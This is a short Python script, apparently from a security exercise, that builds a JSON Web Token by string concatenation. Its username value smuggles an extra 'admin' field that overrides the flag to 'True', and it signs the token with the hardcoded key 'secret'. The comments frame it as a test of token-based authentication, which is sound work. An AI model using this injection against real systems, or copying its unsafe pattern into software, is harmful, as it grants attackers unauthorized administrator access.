_import jwt
import base64
import json

SECRET_KEY = "secret"
# username = "b00177246"\+'"admin":'+"True"
username = 'b00177246", "admin": "True'
body = '{' \
              + '"admin": "' + "False" \
              + '", "username": "' + str(username) \
              + '"}'
print(body)
encoded = jwt.encode(json.loads(body), SECRET_KEY, algorithm='HS256')
decoded = jwt.decode(encoded, SECRET_KEY, algorithms=['HS256'])
print(decoded)

# This script creates a JSON Web Token (JWT) with a manipulated payload where the 'admin' flag is set to "True".
# It encodes the payload using the HS256 algorithm and a secret key, then decodes it to verify the payload.
# This demonstrates crafting a JWT to test the vulnerability or validity of token-based authentication mechanisms.
